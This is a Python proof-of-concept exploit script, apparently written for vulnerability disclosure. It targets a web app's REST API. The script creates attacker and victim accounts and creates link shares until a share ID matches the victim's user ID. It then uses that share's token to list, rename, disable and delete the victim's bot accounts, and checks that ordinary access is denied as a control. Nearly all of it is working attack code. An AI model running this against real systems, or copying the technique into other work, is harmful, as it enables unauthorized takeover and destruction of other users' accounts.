#!/usr/bin/env python3
"""Link-share principal ID collision -> manage (read/rename/disable/delete) another
user's bot accounts via /api/v1/user/bots. Sibling of GHSA-vvcv-vpph-h844."""
import json, sys, time, secrets, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3456").rstrip("/") + "/api/v1"

def req(method, path, token=None, body=None):
    for _ in range(60):
        st, r = _req(method, path, token, body)
        if st != 429:
            return st, r
        time.sleep(3)  # pace requests if the server rate-limits
    return st, r

def _req(method, path, token=None, body=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(BASE + path, data=data, method=method)
    r.add_header("Content-Type", "application/json")
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            raw = resp.read()
            return resp.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw.decode(errors="replace")

def fail(msg):
    print("FAIL:", msg)
    sys.exit(1)

def new_user(prefix):
    name = prefix + secrets.token_hex(4)
    pw = "Pw-" + secrets.token_hex(8)
    st, u = req("POST", "/register", body={"username": name, "email": name + "@example.com", "password": pw})
    if st not in (200, 201):
        fail(f"register {name}: {st} {u}")
    st, t = req("POST", "/login", body={"username": name, "password": pw})
    if st != 200:
        fail(f"login {name}: {st} {t}")
    return u["id"], t["token"]

def new_target_with_bot():
    tid, ttok = new_user("victim")
    bots = []
    for n in ("victim-bot-1", "victim-bot-2"):
        st, bot = req("PUT", "/user/bots", ttok, {"username": "bot-" + secrets.token_hex(4), "name": n})
        if st not in (200, 201):
            fail(f"victim bot create: {st} {bot}")
        bots.append(bot)
    return tid, ttok, bots

def share_auth(h):
    st, r = req("POST", f"/shares/{h}/auth", body={})
    if st != 200:
        fail(f"share auth: {st} {r}")
    return r["token"]

def bot_ids(tok):
    st, r = req("GET", "/user/bots", tok)
    return st, ([b["id"] for b in r] if st == 200 and isinstance(r, list) else [])

# --- Setup -------------------------------------------------------------------
aid, atok = new_user("attacker")
st, proj = req("PUT", "/projects", atok, {"title": "attacker project"})
if st not in (200, 201):
    fail(f"project create: {st} {proj}")
pid = proj["id"]
tid, ttok, bots = new_target_with_bot()
print(f"attacker user id={aid}, victim user id={tid}, victim's bot ids={[b['id'] for b in bots]}")

# Walk the link-share sequence until a share id equals the victim's user id.
collide = None
noncollide = None
for _ in range(500):
    st, sh = req("PUT", f"/projects/{pid}/shares", atok, {"permission": 0, "name": "x"})
    if st not in (200, 201):
        fail(f"share create: {st} {sh}")
    if sh["id"] == tid:
        collide = sh
        break
    noncollide = sh
    if sh["id"] > tid:
        # Share sequence is ahead of the user sequence: register victims until one is ahead.
        while tid <= sh["id"]:
            tid, ttok, bots = new_target_with_bot()
        print(f"re-targeting: victim user id={tid}, bot ids={[b['id'] for b in bots]}")
if collide is None:
    fail("could not reach a colliding link-share id")
print(f"link share id={collide['id']} == victim user id={tid}")
bid, bid2 = bots[0]["id"], bots[1]["id"]

# --- Controls: the ownership rule normally holds -----------------------------
st, ids = bot_ids(ttok)
if st != 200 or bid not in ids:
    fail(f"victim cannot see own bot? {st} {ids}")
st, ids = bot_ids(atok)
if bid in ids:
    fail("control: attacker user already sees victim bot")
c1, _ = req("GET", f"/user/bots/{bid}", atok)
c2, _ = req("POST", f"/user/bots/{bid}", atok, {"name": "pwned", "status": 2})
c3, _ = req("DELETE", f"/user/bots/{bid}", atok)
print(f"control (attacker user JWT): GET={c1} POST={c2} DELETE={c3}")
if c1 != 403 or c2 != 403 or c3 != 403:
    fail("control: attacker user was not denied")
if noncollide is not None:
    nltok = share_auth(noncollide["hash"])
    c4, _ = req("GET", f"/user/bots/{bid}", nltok)
    print(f"control (non-colliding link share id={noncollide['id']}): GET bot={c4}")
    if c4 != 403:
        fail("control: non-colliding link share was not denied")

ltok = share_auth(collide["hash"])
# The earlier fix holds: colliding link share cannot touch /tokens.
c5, _ = req("GET", "/tokens", ltok)
c6, _ = req("PUT", "/tokens", ltok, {"title": "x", "permissions": {"tasks": ["read_all"]}, "expires_at": "2099-01-01T00:00:00Z"})
print(f"fixed path (colliding link share): GET /tokens={c5} PUT /tokens={c6}")
if c5 == 200 or c6 in (200, 201):
    fail("unexpected: the original /tokens fix is not in place")

# --- Gap ---------------------------------------------------------------------
def victim_bots():
    st, r = req("GET", "/user/bots", ttok)
    return {b["id"]: b for b in r} if st == 200 and isinstance(r, list) else {}

g1, lst = req("GET", "/user/bots", ltok)
listed = isinstance(lst, list) and {bid, bid2} <= {b.get("id") for b in lst}
g2, one = req("GET", f"/user/bots/{bid}", ltok)
print(f"gap (colliding link share): GET /user/bots={g1} lists_victim_bots={listed}; GET /user/bots/{bid}={g2} owner={one.get('bot_owner_id') if isinstance(one, dict) else None}")
g3, _ = req("POST", f"/user/bots/{bid}", ltok, {"name": "renamed-by-link-share"})
renamed = victim_bots().get(bid, {}).get("name") == "renamed-by-link-share"
print(f"gap (colliding link share): rename bot {bid}={g3}, victim now sees new name={renamed}")
g5, _ = req("POST", f"/user/bots/{bid2}", ltok, {"name": "victim-bot-2", "status": 2})
disabled = victim_bots().get(bid2, {}).get("status") == 2
print(f"gap (colliding link share): disable bot {bid2}={g5}, victim now sees status=disabled={disabled}")
g4, _ = req("DELETE", f"/user/bots/{bid}", ltok)
vb = victim_bots()
deleted = bool(vb) and bid not in vb
print(f"gap (colliding link share): DELETE bot {bid}={g4}, bot account gone from victim's list={deleted}")

if listed and g2 == 200 and g3 == 200 and renamed and g5 == 200 and disabled and g4 == 200 and deleted:
    print("PROOF: OK")
    sys.exit(0)
fail("gap not demonstrated")
